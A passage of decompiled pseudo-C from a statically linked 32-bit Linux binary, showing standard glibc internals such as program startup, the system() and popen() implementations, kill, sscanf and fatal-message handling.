  int *piVar5;
  char *unaff_EBX;
  undefined1 *puVar6;
  undefined1 *puVar7;
  char *unaff_EDI;
  char *pcVar8;
  int in_GS_OFFSET;
  undefined8 uVar9;
  int aiStackY_250 [9];
  undefined1 auStack_21c [8];
  int local_214;
  utsname local_202;
  char local_7c [64];
  undefined1 local_3c [28];
  undefined4 local_20;
  undefined4 local_1c;
  
  __libc_multiple_libcs = 0;
  environ = (int *)(param_3 + 4 + param_2 * 4);
  __libc_stack_end = param_7;
  piVar5 = environ;
  do {
    iVar3 = *piVar5;
    piVar5 = piVar5 + 1;
  } while (iVar3 != 0);
  _dl_aux_init();
  puVar6 = auStack_21c;
  if (__libc_multiple_libcs == 0) {
    iVar3 = uname(&local_202);
    if (iVar3 == 0) {
      unaff_EDI = local_202.release;
LAB_080a9465:
      pcVar8 = (char *)0x0;
      local_214 = 0;
      do {
        if (9 < (byte)(*unaff_EDI - 0x30U)) break;
        uVar1 = (int)*unaff_EDI - 0x30;
        unaff_EBX = unaff_EDI + 1;
        cVar2 = unaff_EDI[1];
        while ((byte)(cVar2 - 0x30U) < 10) {
          uVar1 = cVar2 + -0x30 + uVar1 * 10;
          unaff_EBX = unaff_EBX + 1;
          cVar2 = *unaff_EBX;
        }
        local_214 = local_214 + 1;
        pcVar8 = (char *)((int)pcVar8 << 8 | uVar1);
        unaff_EDI = unaff_EBX + 1;
      } while (cVar2 == '.');
      unaff_EDI = pcVar8;
      if (local_214 < 3) {
        pcVar8 = (char *)((int)pcVar8 << (('\x03' - (char)local_214) * '\b' & 0x1fU));
        unaff_EDI = pcVar8;
      }
    }
    else {
      unaff_EBX = (char *)open("/proc/sys/kernel/osrelease",0);
      if (-1 < (int)unaff_EBX) {
        unaff_EDI = local_7c;
        iVar3 = read((int)unaff_EBX,unaff_EDI,0x40);
        close((int)unaff_EBX);
        if (0 < iVar3) {
          if (0x3f < iVar3) {
            iVar3 = 0x3f;
          }
          local_7c[iVar3] = '\0';
          goto LAB_080a9465;
        }
      }
      pcVar8 = (char *)0xffffffff;
    }
    uVar9 = CONCAT44(_dl_osversion,pcVar8);
    puVar7 = auStack_21c;
    if ((int)pcVar8 < 0) {
      puVar7 = &stack0xfffffdd4;
      uVar9 = __libc_fatal();
LAB_080a9658:
      pcVar8 = (char *)uVar9;
      puVar6 = puVar7;
      if (pcVar8 < (char *)((ulonglong)uVar9 >> 0x20)) goto LAB_080a94ea;
    }
    else {
      puVar6 = auStack_21c;
      if (_dl_osversion != (char *)0x0) goto LAB_080a9658;
LAB_080a94ea:
      puVar7 = puVar6;
      _dl_osversion = pcVar8;
    }
    puVar6 = puVar7;
    if (0x20413 < (int)pcVar8) goto LAB_080a94fb;
    puVar6 = puVar7 + -0x10;
    *(char **)(puVar7 + -0x10) = "FATAL: kernel too old\n";
    *(undefined4 *)(puVar7 + -0x14) = 0x80a9627;
    __libc_fatal();
  }
  else {
LAB_080a94fb:
    *(undefined4 *)(puVar6 + -4) = 0x80a9500;
    __pthread_initialize_minimal_internal();
    if (param_6 != 0) {
      *(int *)(puVar6 + -4) = param_6;
      *(undefined4 *)(puVar6 + -8) = 0;
      *(undefined4 *)(puVar6 + -0xc) = 0;
      *(int *)(puVar6 + -0x10) = param_6;
      *(undefined4 *)(puVar6 + -0x14) = 0x80a9514;
      __cxa_atexit();
    }
    *(char **)(puVar6 + -4) = unaff_EDI;
    *(int **)(puVar6 + -8) = environ;
    *(int *)(puVar6 + -0xc) = param_3;
    *(int *)(puVar6 + -0x10) = param_2;
    *(undefined4 *)(puVar6 + -0x14) = 0x80a9529;
    __libc_init_first();
    if (param_5 != 0) {
      *(char **)(puVar6 + -4) = unaff_EBX;
      *(undefined4 *)(puVar6 + -8) = 0;
      *(undefined4 *)(puVar6 + -0xc) = 0;
      *(int *)(puVar6 + -0x10) = param_5;
      *(undefined4 *)(puVar6 + -0x14) = 0x80a9540;
      __cxa_atexit();
    }
    if (__libc_enable_secure == 0) goto LAB_080a9551;
  }
  *(undefined4 *)(puVar6 + -4) = 0x80a962c;
  __libc_check_standard_fds();
LAB_080a9551:
  if (param_4 != (code *)0x0) {
    *(undefined4 *)(puVar6 + -4) = 0x80a955b;
    (*param_4)();
  }
  *(undefined1 **)(puVar6 + -0x10) = local_3c;
  *(undefined4 *)(puVar6 + -0x14) = 0x80a9567;
  iVar3 = _setjmp(*(__jmp_buf_tag **)(puVar6 + -0x10));
  if (iVar3 == 0) {
    local_20 = *(undefined4 *)(in_GS_OFFSET + 0x54);
    local_1c = *(undefined4 *)(in_GS_OFFSET + 0x50);
    *(undefined1 **)(in_GS_OFFSET + 0x54) = local_3c;
    *(undefined1 **)(puVar6 + -4) = local_3c;
    *(int **)(puVar6 + -8) = environ;
    *(int *)(puVar6 + -0xc) = param_3;
    *(int *)(puVar6 + -0x10) = param_2;
    *(undefined4 *)(puVar6 + -0x14) = 0x80a959d;
    uVar4 = (*param_1)();
  }
  else {
    *(undefined4 *)(puVar6 + -4) = 0x80a9636;
    __nptl_deallocate_tsd();
    LOCK();
    __nptl_nthreads = __nptl_nthreads + -1;
    UNLOCK();
    if (__nptl_nthreads != 0) {
      *(undefined4 *)(puVar6 + -0x10) = 0;
      *(undefined4 *)(puVar6 + -0x14) = 0x80a9671;
      iVar3 = __exit_thread();
      *(int *)(in_GS_OFFSET + -0x18) = -iVar3;
      return 0xffffffff;
    }
    uVar4 = 0;
  }
  *(undefined4 *)(puVar6 + -0x10) = uVar4;
  *(undefined4 *)(puVar6 + -0x14) = 0x80a95a9;
  exit(*(int *)(puVar6 + -0x10));
}

// ---- __libc_check_standard_fds @ 080a9690 ----

void __libc_check_standard_fds(void)

{
  int iVar1;
  undefined4 extraout_EDX;
  int in_GS_OFFSET;
  stat64 local_64;
  
  iVar1 = fcntl(0,1);
  if (((iVar1 == -1) && (*(int *)(in_GS_OFFSET + -0x18) == 9)) &&
     ((iVar1 = __open_nocancel("/dev/null",0x20000,0,0xffffffe8), iVar1 != 0 ||
      (((iVar1 = __fxstat64(3,0,&local_64), iVar1 != 0 || ((local_64.st_mode & 0xf000) != 0x2000))
       || ((int)local_64.st_rdev != 0x103 || local_64.st_rdev._4_4_ != 0)))))) {
    do {
    } while( true );
  }
  iVar1 = fcntl(1,1);
  if (((iVar1 == -1) && (*(int *)(in_GS_OFFSET + -0x18) == 9)) &&
     (((iVar1 = __open_nocancel("/dev/null",0x20002,0,0xffffffe8), iVar1 != 1 ||
       ((iVar1 = __fxstat64(3,1,&local_64), iVar1 != 0 || ((local_64.st_mode & 0xf000) != 0x2000))))
      || ((int)local_64.st_rdev != 0x103 || local_64.st_rdev._4_4_ != 0)))) {
    do {
    } while( true );
  }
  iVar1 = fcntl(2,1);
  if (((iVar1 == -1) && (*(int *)(in_GS_OFFSET + -0x18) == 9)) &&
     ((iVar1 = __open_nocancel("/dev/null",0x20002,0,extraout_EDX), iVar1 != 2 ||
      (((iVar1 = __fxstat64(3,2,&local_64), iVar1 != 0 || ((local_64.st_mode & 0xf000) != 0x2000))
       || ((int)local_64.st_rdev != 0x103 || local_64.st_rdev._4_4_ != 0)))))) {
    do {
    } while( true );
  }
  return;
}

// ---- kill @ 080aa1d0 ----

int kill(__pid_t __pid,int __sig)

{
  code *pcVar1;
  uint uVar2;
  int in_GS_OFFSET;
  
  pcVar1 = (code *)swi(0x80);
  uVar2 = (*pcVar1)();
  if (uVar2 < 0xfffff001) {
    return uVar2;
  }
  *(uint *)(in_GS_OFFSET + -0x18) = -uVar2;
  return -1;
}

// ---- do_system @ 080aba48 ----

/* WARNING: Instruction at (ram,0x080abbfe) overlaps instruction at (ram,0x080abbfd)
    */
int do_system(void)

{
  code *pcVar1;
  int iVar2;
  uint uVar3;
  int iVar4;
  undefined4 uVar5;
  int in_GS_OFFSET;
  undefined4 extraout_var;
  undefined4 uVar6;
  _union_1051 local_144;
  sigset_t local_140;
  undefined4 local_c0;
  sigset_t local_b8;
  char *local_38;
  undefined *local_34;
  undefined4 local_2c;
  code *local_28;
  uint *local_24;
  uint local_18;
  int local_14;
  
  local_144 = (_union_1051)0x1;
  local_c0 = 0;
  memset(&local_140,0,0x80);
  iVar4 = lock;
  if (*(int *)(in_GS_OFFSET + 0xc) == 0) {
    if (lock == 0) {
      lock = 1;
    }
  }
  else {
    LOCK();
    if (lock == 0) {
      lock = 1;
    }
    UNLOCK();
  }
  uVar6 = extraout_var;
  if (iVar4 != 0) {
    __lll_mutex_lock_wait();
  }
  sa_refcntr = sa_refcntr + 1;
  if (sa_refcntr == 1) {
    iVar4 = sigaction(2,(sigaction *)&local_144,(sigaction *)intr);
    if (iVar4 < 0) {
      sa_refcntr = sa_refcntr + -1;
      goto LAB_080abc87;
    }
    iVar4 = sigaction(3,(sigaction *)&local_144,(sigaction *)quit);
    if (-1 < iVar4) goto LAB_080ababc;
    uVar5 = *(undefined4 *)(in_GS_OFFSET + -0x18);
    sa_refcntr = sa_refcntr + -1;
  }
  else {
LAB_080ababc:
    if (*(int *)(in_GS_OFFSET + 0xc) == 0) {
      lock = lock + -1;
    }
    LOCK();
    lock = lock + -1;
    UNLOCK();
    if (lock != 0) {
      __lll_mutex_unlock_wake(uVar6);
    }
    local_140.__val[0] = local_140.__val[0] | 0x10000;
    iVar2 = sigprocmask(0,&local_140,&local_b8);
    iVar4 = lock;
    if (-1 < iVar2) {
      local_28 = cancel_handler;
      local_24 = &local_18;
      pcVar1 = (code *)swi(0x80);
      local_18 = (*pcVar1)();
      if (0xfffff000 < local_18) {
        *(uint *)(in_GS_OFFSET + -0x18) = -local_18;
        local_18 = 0xffffffff;
      }
      if (local_18 == 0) {
        local_38 = "sh";
        local_34 = &DAT_08108d58;
        local_2c = 0;
        sigaction(2,(sigaction *)intr,(sigaction *)0x0);
        sigaction(3,(sigaction *)quit,(sigaction *)0x0);
        sigprocmask(2,&local_b8,(sigset_t *)0x0);
        lock = 0;
        sa_refcntr = 0;
        execve("/bin/sh",&local_38,environ);
        _exit(0x7f);
      }
      if ((int)local_18 < 0) {
LAB_080abb6e:
        local_14 = -1;
      }
      else {
        do {
          uVar3 = waitpid(local_18,&local_14,0);
          if (uVar3 != 0xffffffff) break;
        } while (*(int *)(in_GS_OFFSET + -0x18) == 4);
        if (local_18 != uVar3) goto LAB_080abb6e;
      }
      iVar4 = lock;
      if (*(int *)(in_GS_OFFSET + 0xc) == 0) {
        if (lock == 0) {
          lock = 1;
        }
      }
      else {
        LOCK();
        if (lock == 0) {
          lock = 1;
        }
        UNLOCK();
      }
      if (iVar4 != 0) {
        __lll_mutex_lock_wait();
      }
      sa_refcntr = sa_refcntr + -1;
      if (sa_refcntr == 0) {
        iVar4 = sigaction(2,(sigaction *)intr,(sigaction *)0x0);
        iVar2 = sigaction(3,(sigaction *)quit,(sigaction *)0x0);
        if (iVar4 == 0 && iVar2 == 0) goto LAB_080abbd4;
      }
      else {
LAB_080abbd4:
        iVar4 = sigprocmask(2,&local_b8,(sigset_t *)0x0);
        if (iVar4 == 0) goto LAB_080abbf2;
      }
      local_14 = -1;
LAB_080abbf2:
      if (*(int *)(in_GS_OFFSET + 0xc) == 0) {
        lock = lock + -1;
      }
      LOCK();
      lock = lock + -1;
      UNLOCK();
      if (lock != 0) {
        __lll_mutex_unlock_wake();
      }
      return local_14;
    }
    if (*(int *)(in_GS_OFFSET + 0xc) == 0) {
      if (lock == 0) {
        lock = 1;
      }
    }
    else {
      LOCK();
      if (lock == 0) {
        lock = 1;
      }
      UNLOCK();
    }
    if (iVar4 != 0) {
      __lll_mutex_lock_wait();
    }
    sa_refcntr = sa_refcntr + -1;
    if (sa_refcntr != 0) goto LAB_080abc87;
    uVar5 = *(undefined4 *)(in_GS_OFFSET + -0x18);
    sigaction(3,(sigaction *)quit,(sigaction *)0x0);
  }
  sigaction(2,(sigaction *)intr,(sigaction *)0x0);
  *(undefined4 *)(in_GS_OFFSET + -0x18) = uVar5;
LAB_080abc87:
  if (*(int *)(in_GS_OFFSET + 0xc) == 0) {
    lock = lock + -1;
  }
  LOCK();
  lock = lock + -1;
  UNLOCK();
  if (lock != 0) {
    __lll_mutex_unlock_wake(uVar6);
  }
  return 0xffffffff;
}

// ---- _L_mutex_lock_28 @ 080abea3 ----

/* WARNING: Instruction at (ram,0x080abbfe) overlaps instruction at (ram,0x080abbfd)
    */
undefined4 _L_mutex_lock_28(void)

{
  code *pcVar1;
  int iVar2;
  uint uVar3;
  __pid_t _Var4;
  int iVar5;
  undefined4 uVar6;
  sigset_t *unaff_EBX;
  int unaff_EBP;
  sigaction *unaff_ESI;
  int in_GS_OFFSET;
  
  __lll_mutex_lock_wait();
  sa_refcntr = sa_refcntr + 1;
  if (sa_refcntr == 1) {
    iVar5 = sigaction(2,unaff_ESI,(sigaction *)intr);
    if (iVar5 < 0) {
      sa_refcntr = sa_refcntr + -1;
      goto LAB_080abc87;
    }
    iVar5 = sigaction(3,unaff_ESI,(sigaction *)quit);
    if (-1 < iVar5) goto LAB_080ababc;
    uVar6 = *(undefined4 *)(in_GS_OFFSET + -0x18);
    sa_refcntr = sa_refcntr + -1;
  }
  else {
LAB_080ababc:
    if (*(int *)(in_GS_OFFSET + 0xc) == 0) {
      lock = lock + -1;
    }
    LOCK();
    lock = lock + -1;
    UNLOCK();
    if (lock != 0) {
      __lll_mutex_unlock_wake();
    }
    *(uint *)(unaff_EBP + -0x13c) = *(uint *)(unaff_EBP + -0x13c) | 0x10000;
    iVar2 = sigprocmask(0,unaff_EBX,(sigset_t *)(unaff_EBP + -0xb4));
    iVar5 = lock;
    if (-1 < iVar2) {
      *(code **)(unaff_EBP + -0x24) = cancel_handler;
      *(int *)(unaff_EBP + -0x20) = unaff_EBP + -0x14;
      pcVar1 = (code *)swi(0x80);
      uVar3 = (*pcVar1)();
      if (0xfffff000 < uVar3) {
        *(uint *)(in_GS_OFFSET + -0x18) = -uVar3;
        uVar3 = 0xffffffff;
      }
      *(uint *)(unaff_EBP + -0x14) = uVar3;
      if (uVar3 == 0) {
        *(undefined **)(unaff_EBP + -0x34) = &DAT_08108d60;
        *(undefined **)(unaff_EBP + -0x30) = &DAT_08108d58;
        *(undefined4 *)(unaff_EBP + -0x2c) = *(undefined4 *)(unaff_EBP + -0x144);
        *(undefined4 *)(unaff_EBP + -0x28) = 0;
        sigaction(2,(sigaction *)intr,(sigaction *)0x0);
        sigaction(3,(sigaction *)quit,(sigaction *)0x0);
        sigprocmask(2,(sigset_t *)(unaff_EBP + -0xb4),(sigset_t *)0x0);
        lock = 0;
        sa_refcntr = 0;
        execve("/bin/sh",(char **)(unaff_EBP + -0x34),environ);
        _exit(0x7f);
      }
      if ((int)uVar3 < 0) {
LAB_080abb6e:
        *(undefined4 *)(unaff_EBP + -0x10) = 0xffffffff;
      }
      else {
        do {
          _Var4 = waitpid(*(__pid_t *)(unaff_EBP + -0x14),(int *)(unaff_EBP + -0x10),0);
          if (_Var4 != -1) break;
        } while (*(int *)(in_GS_OFFSET + -0x18) == 4);
        if (*(int *)(unaff_EBP + -0x14) != _Var4) goto LAB_080abb6e;
      }
      iVar5 = lock;
      if (*(int *)(in_GS_OFFSET + 0xc) == 0) {
        if (lock == 0) {
          lock = 1;
        }
      }
      else {
        LOCK();
        if (lock == 0) {
          lock = 1;
        }
        UNLOCK();
      }
      if (iVar5 != 0) {
        __lll_mutex_lock_wait();
      }
      sa_refcntr = sa_refcntr + -1;
      if (sa_refcntr == 0) {
        iVar5 = sigaction(2,(sigaction *)intr,(sigaction *)0x0);
        iVar2 = sigaction(3,(sigaction *)quit,(sigaction *)0x0);
        if (iVar5 == 0 && iVar2 == 0) goto LAB_080abbd4;
      }
      else {
LAB_080abbd4:
        iVar5 = sigprocmask(2,(sigset_t *)(unaff_EBP + -0xb4),(sigset_t *)0x0);
        if (iVar5 == 0) goto LAB_080abbf2;
      }
      *(undefined4 *)(unaff_EBP + -0x10) = 0xffffffff;
LAB_080abbf2:
      if (*(int *)(in_GS_OFFSET + 0xc) == 0) {
        lock = lock + -1;
      }
      LOCK();
      lock = lock + -1;
      UNLOCK();
      if (lock != 0) {
        __lll_mutex_unlock_wake();
      }
      return *(undefined4 *)(unaff_EBP + -0x10);
    }
    if (*(int *)(in_GS_OFFSET + 0xc) == 0) {
      if (lock == 0) {
        lock = 1;
      }
    }
    else {
      LOCK();
      if (lock == 0) {
        lock = 1;
      }
      UNLOCK();
    }
    if (iVar5 != 0) {
      __lll_mutex_lock_wait();
    }
    sa_refcntr = sa_refcntr + -1;
    if (sa_refcntr != 0) goto LAB_080abc87;
    uVar6 = *(undefined4 *)(in_GS_OFFSET + -0x18);
    sigaction(3,(sigaction *)quit,(sigaction *)0x0);
  }
  sigaction(2,(sigaction *)intr,(sigaction *)0x0);
  *(undefined4 *)(in_GS_OFFSET + -0x18) = uVar6;
LAB_080abc87:
  if (*(int *)(in_GS_OFFSET + 0xc) == 0) {
    lock = lock + -1;
  }
  LOCK();
  lock = lock + -1;
  UNLOCK();
  if (lock != 0) {
    __lll_mutex_unlock_wake();
  }
  return 0xffffffff;
}

// ---- _L_mutex_unlock_44 @ 080abeb3 ----

/* WARNING: Instruction at (ram,0x080abbfe) overlaps instruction at (ram,0x080abbfd)
    */
undefined4 _L_mutex_unlock_44(void)

{
  undefined4 uVar1;
  code *pcVar2;
  int iVar3;
  uint uVar4;
  __pid_t _Var5;
  int iVar6;
  sigset_t *unaff_EBX;
  int unaff_EBP;
  int in_GS_OFFSET;
  
  __lll_mutex_unlock_wake();
  *(uint *)(unaff_EBP + -0x13c) = *(uint *)(unaff_EBP + -0x13c) | 0x10000;
  iVar3 = sigprocmask(0,unaff_EBX,(sigset_t *)(unaff_EBP + -0xb4));
  iVar6 = lock;
  if (iVar3 < 0) {
    if (*(int *)(in_GS_OFFSET + 0xc) == 0) {
      if (lock == 0) {
        lock = 1;
      }
    }
    else {
      LOCK();
      if (lock == 0) {
        lock = 1;
      }
      UNLOCK();
    }
    if (iVar6 != 0) {
      __lll_mutex_lock_wait();
    }
    sa_refcntr = sa_refcntr + -1;
    if (sa_refcntr == 0) {
      uVar1 = *(undefined4 *)(in_GS_OFFSET + -0x18);
      sigaction(3,(sigaction *)quit,(sigaction *)0x0);
      sigaction(2,(sigaction *)intr,(sigaction *)0x0);
      *(undefined4 *)(in_GS_OFFSET + -0x18) = uVar1;
    }
    if (*(int *)(in_GS_OFFSET + 0xc) == 0) {
      lock = lock + -1;
    }
    LOCK();
    lock = lock + -1;
    UNLOCK();
    if (lock != 0) {
      __lll_mutex_unlock_wake();
    }
    return 0xffffffff;
  }
  *(code **)(unaff_EBP + -0x24) = cancel_handler;
  *(int *)(unaff_EBP + -0x20) = unaff_EBP + -0x14;
  pcVar2 = (code *)swi(0x80);
  uVar4 = (*pcVar2)();
  if (0xfffff000 < uVar4) {
    *(uint *)(in_GS_OFFSET + -0x18) = -uVar4;
    uVar4 = 0xffffffff;
  }
  *(uint *)(unaff_EBP + -0x14) = uVar4;
  if (uVar4 == 0) {
    *(undefined **)(unaff_EBP + -0x34) = &DAT_08108d60;
    *(undefined **)(unaff_EBP + -0x30) = &DAT_08108d58;
    *(undefined4 *)(unaff_EBP + -0x2c) = *(undefined4 *)(unaff_EBP + -0x144);
    *(undefined4 *)(unaff_EBP + -0x28) = 0;
    sigaction(2,(sigaction *)intr,(sigaction *)0x0);
    sigaction(3,(sigaction *)quit,(sigaction *)0x0);
    sigprocmask(2,(sigset_t *)(unaff_EBP + -0xb4),(sigset_t *)0x0);
    lock = 0;
    sa_refcntr = 0;
    execve("/bin/sh",(char **)(unaff_EBP + -0x34),environ);
    _exit(0x7f);
  }
  if ((int)uVar4 < 0) {
LAB_080abb6e:
    *(undefined4 *)(unaff_EBP + -0x10) = 0xffffffff;
  }
  else {
    do {
      _Var5 = waitpid(*(__pid_t *)(unaff_EBP + -0x14),(int *)(unaff_EBP + -0x10),0);
      if (_Var5 != -1) break;
    } while (*(int *)(in_GS_OFFSET + -0x18) == 4);
    if (*(int *)(unaff_EBP + -0x14) != _Var5) goto LAB_080abb6e;
  }
  iVar6 = lock;
  if (*(int *)(in_GS_OFFSET + 0xc) == 0) {
    if (lock == 0) {
      lock = 1;
    }
  }
  else {
    LOCK();
    if (lock == 0) {
      lock = 1;
    }
    UNLOCK();
  }
  if (iVar6 != 0) {
    __lll_mutex_lock_wait();
  }
  sa_refcntr = sa_refcntr + -1;
  if (sa_refcntr == 0) {
    iVar6 = sigaction(2,(sigaction *)intr,(sigaction *)0x0);
    iVar3 = sigaction(3,(sigaction *)quit,(sigaction *)0x0);
    if (iVar6 == 0 && iVar3 == 0) goto LAB_080abbd4;
  }
  else {
LAB_080abbd4:
    iVar6 = sigprocmask(2,(sigset_t *)(unaff_EBP + -0xb4),(sigset_t *)0x0);
    if (iVar6 == 0) goto LAB_080abbf2;
  }
  *(undefined4 *)(unaff_EBP + -0x10) = 0xffffffff;
LAB_080abbf2:
  if (*(int *)(in_GS_OFFSET + 0xc) == 0) {
    lock = lock + -1;
  }
  LOCK();
  lock = lock + -1;
  UNLOCK();
  if (lock != 0) {
    __lll_mutex_unlock_wake();
  }
  return *(undefined4 *)(unaff_EBP + -0x10);
}

// ---- fscanf @ 080ac190 ----

int fscanf(FILE *__stream,char *__format,...)

{
  int iVar1;
  
  iVar1 = vfscanf(__stream,__format,&stack0x0000000c);
  return iVar1;
}

// ---- sscanf @ 080ac1a8 ----

int sscanf(char *__s,char *__format,...)

{
  int iVar1;
  
  iVar1 = vsscanf(__s,__format,&stack0x0000000c);
  return iVar1;
}

// ---- _IO_proc_open @ 080acae8 ----

/* WARNING: Instruction at (ram,0x080acc16) overlaps instruction at (ram,0x080acc15)
    */
uint * _IO_proc_open(uint *param_1,undefined4 param_2,char *param_3)

{
  char cVar1;
  int iVar2;
  int iVar3;
  uint uVar4;
  int extraout_EDX;
  int in_GS_OFFSET;
  uint local_24;
  uint local_20;
  uint local_1c;
  uint local_18;
  uint local_14;
  
  if ((param_1[0xe] != 0xffffffff) || (iVar3 = pipe((int *)&local_24), iVar3 < 0)) {
    return (uint *)0x0;
  }
  if (*param_3 == 'r') {
    if (param_3[1] == '\0') {
      local_18 = local_24;
      local_1c = local_20;
      local_14 = 8;
      goto LAB_080acb60;
    }
  }
  else if ((*param_3 == 'w') && (param_3[1] == '\0')) {
    local_18 = local_20;
    local_1c = local_24;
    local_14 = 4;
LAB_080acb60:
    uVar4 = fork();
    param_1[0x26] = uVar4;
    if (uVar4 == 0) {
      cVar1 = *param_3;
      __close_nocancel(local_18);
      uVar4 = (uint)proc_file_chain;
      if ((cVar1 == 'r') != local_1c) {
        dup2(local_1c,(uint)(cVar1 == 'r'));
        __close_nocancel(local_1c);
        uVar4 = (uint)proc_file_chain;
      }
      for (; uVar4 != 0; uVar4 = *(uint *)(uVar4 + 0x9c)) {
        __close_nocancel(*(undefined4 *)(uVar4 + 0x38));
      }
      execl("/bin/sh","sh",&DAT_08108d58,param_2,0);
      _exit(0x7f);
    }
    __close_nocancel(local_1c);
    if (-1 < (int)uVar4) {
      param_1[0xe] = local_18;
      iVar3 = proc_file_chain_lock;
      iVar2 = DAT_08139b74;
      if (*(int *)(in_GS_OFFSET + 8) != DAT_08139b74) {
        if (*(int *)(in_GS_OFFSET + 0xc) == 0) {
          if (proc_file_chain_lock == 0) {
            proc_file_chain_lock = 1;
          }
        }
        else {
          LOCK();
          if (proc_file_chain_lock == 0) {
            proc_file_chain_lock = 1;
          }
          UNLOCK();
        }
        iVar2 = *(int *)(in_GS_OFFSET + 8);
        if (iVar3 != 0) {
          __lll_mutex_lock_wait(unlock,0);
          iVar2 = extraout_EDX;
        }
      }
      DAT_08139b74 = iVar2;
      iVar3 = DAT_08139b70;
      param_1[0x27] = (uint)proc_file_chain;
      proc_file_chain = param_1;
      if (iVar3 == 0) {
        DAT_08139b74 = 0;
        if (*(int *)(in_GS_OFFSET + 0xc) == 0) {
          proc_file_chain_lock = proc_file_chain_lock + -1;
        }
        LOCK();
        proc_file_chain_lock = proc_file_chain_lock + -1;
        UNLOCK();
        if (proc_file_chain_lock != 0) {
          __lll_mutex_unlock_wake();
        }
      }
      *param_1 = *param_1 & 0xfffffff3 | local_14 & 0xc;
      return param_1;
    }
    __close_nocancel(local_18);
    return (uint *)0x0;
  }
  __close_nocancel(local_24);
  __close_nocancel(local_20);
  *(undefined4 *)(in_GS_OFFSET + -0x18) = 0x16;
  return (uint *)0x0;
}

// ---- vsscanf @ 080ad0e0 ----

int vsscanf(char *__s,char *__format,__gnuc_va_list __arg)

{
  int iVar1;
  _IO_FILE local_a8;
  undefined1 *local_14;
  
  local_a8._lock = (_IO_lock_t *)0x0;
  _IO_no_init(&local_a8,0x8000,0xffffffff,0,0);
  local_14 = _IO_str_jumps;
  _IO_str_init_static_internal(&local_a8,__s,0,0);
  iVar1 = _IO_vfscanf(&local_a8,__format,__arg,(int *)0x0);
  return iVar1;
}

// ---- __libc_message @ 080ae518 ----

void __libc_message(int param_1,char *param_2)

{
  code *pcVar1;
  bool bVar2;
  char **ppcVar3;
  char *pcVar4;
  uint uVar5;
  undefined4 uVar6;
  int iVar7;
  undefined4 *puVar8;
  char cVar9;
  undefined4 *puVar10;
  char cVar11;
  char *pcVar12;
  int iVar13;
  char **ppcVar14;
  char **ppcVar15;
  undefined1 *puVar16;
  undefined1 *puVar17;
  char *local_52c [2];
  int local_524;
  int local_520;
  uint local_51c;
  undefined1 local_518 [1024];
  undefined1 local_118 [4];
  undefined1 local_114 [252];
  undefined4 *local_18;
  undefined4 *local_14;
  
  local_18 = (undefined4 *)&stack0x0000000c;
  local_14 = local_18;
  pcVar4 = __secure_getenv("LIBC_FATAL_STDERR_");
  if ((pcVar4 == (char *)0x0) || (*pcVar4 == '\0')) {
    local_524 = __open_nocancel(&DAT_08108f67,0x902);
    if (local_524 == -1) goto LAB_080ae549;
    cVar11 = *param_2;
  }
  else {
LAB_080ae549:
    local_524 = 2;
    cVar11 = *param_2;
  }
  ppcVar15 = local_52c;
  if (cVar11 != '\0') {
    local_52c[0] = param_2;
    local_520 = 0;
    pcVar4 = param_2;
    ppcVar3 = local_52c;
    puVar8 = (undefined4 *)0x0;
    cVar9 = cVar11;
LAB_080ae591:
    do {
      ppcVar14 = ppcVar3;
      if (cVar9 == '%') {
        if (pcVar4[1] != 's') {
          ppcVar14[-1] = (char *)0x25;
          ppcVar14[-2] = pcVar4 + 1;
          ppcVar14[-3] = (char *)0x80ae589;
          pcVar4 = strchrnul(ppcVar14[-2],(int)ppcVar14[-1]);
          cVar9 = *pcVar4;
          goto joined_r0x080ae5a7;
        }
      }
      else {
        ppcVar14[-1] = (char *)0x25;
        ppcVar14[-2] = pcVar4 + 1;
        ppcVar14[-3] = (char *)0x80ae5a1;
        pcVar4 = strchrnul(ppcVar14[-2],(int)ppcVar14[-1]);
        cVar9 = *pcVar4;
joined_r0x080ae5a7:
        ppcVar3 = ppcVar14;
        if (cVar9 != '\0') goto LAB_080ae591;
      }
      puVar10 = local_14;
      iVar13 = local_520;
      pcVar12 = local_52c[0];
      if ((cVar11 == '%') && (local_52c[0][1] == 's')) {
        local_14 = local_14 + 1;
        pcVar12 = (char *)*puVar10;
        uVar5 = 0xffffffff;
        pcVar4 = pcVar12;
        do {
          if (uVar5 == 0) break;
          uVar5 = uVar5 - 1;
          cVar11 = *pcVar4;
          pcVar4 = pcVar4 + 1;
        } while (cVar11 != '\0');
        iVar7 = ~uVar5 - 1;
        local_52c[0] = local_52c[0] + 2;
      }
      else {
        iVar7 = (int)pcVar4 - (int)local_52c[0];
        local_52c[0] = pcVar4;
      }
      ppcVar15 = ppcVar14 + -7;
      puVar10 = (undefined4 *)((int)ppcVar14 - 0xdU & 0xfffffff0);
      *puVar10 = pcVar12;
      puVar10[1] = iVar7;
      puVar10[2] = puVar8;
      local_520 = local_520 + 1;
      cVar11 = *local_52c[0];
      pcVar4 = local_52c[0];
      ppcVar3 = ppcVar14 + -7;
      puVar8 = puVar10;
      cVar9 = cVar11;
    } while (cVar11 != '\0');
    if (0 < local_520) {
      iVar7 = -(local_520 * 8 + 0x10);
      puVar16 = (undefined1 *)((int)ppcVar14 + iVar7 + -0x1c);
      if (iVar13 < 0) {
        local_51c = 0;
      }
      else {
        puVar8 = (undefined4 *)(((int)ppcVar14 + iVar7 + -0xd & 0xfffffff0U) + iVar13 * 8);
        local_51c = 0;
        iVar13 = 0;
        do {
          *puVar8 = *puVar10;
          puVar8[1] = puVar10[1];
          local_51c = local_51c + puVar10[1];
          puVar10 = (undefined4 *)puVar10[2];
          iVar13 = iVar13 + 1;
          puVar8 = puVar8 + -2;
          puVar16 = (undefined1 *)((int)ppcVar14 + iVar7 + -0x1c);
        } while (local_520 != iVar13);
      }
      do {
        pcVar1 = (code *)swi(0x80);
        uVar5 = (*pcVar1)();
        ppcVar15 = (char **)(puVar16 + 4);
        puVar17 = puVar16 + 4;
        if (uVar5 < 0xfffff001) break;
        puVar16 = puVar16 + 4;
      } while (uVar5 == 0xfffffffc);
      if (uVar5 == local_51c) {
        bVar2 = true;
        ppcVar15 = (char **)puVar17;
        goto LAB_080ae627;
      }
    }
  }
  bVar2 = false;
  ppcVar15[-1] = (char *)local_18;
  ppcVar15[-2] = param_2;
  ppcVar15[-3] = (char *)0x3;
  ppcVar15[-4] = (char *)0x80ae624;
  vsyslog((int)ppcVar15[-3],ppcVar15[-2],ppcVar15[-1]);
LAB_080ae627:
  if (param_1 == 0) {
    return;
  }
  if ((1 < param_1) && (bVar2)) {
    ppcVar15[-1] = (char *)0x40;
    ppcVar15[-2] = local_118;
    ppcVar15[-3] = (char *)0x80ae72f;
    iVar13 = backtrace();
    if (2 < iVar13) {
      ppcVar15[-1] = (char *)0x1d;
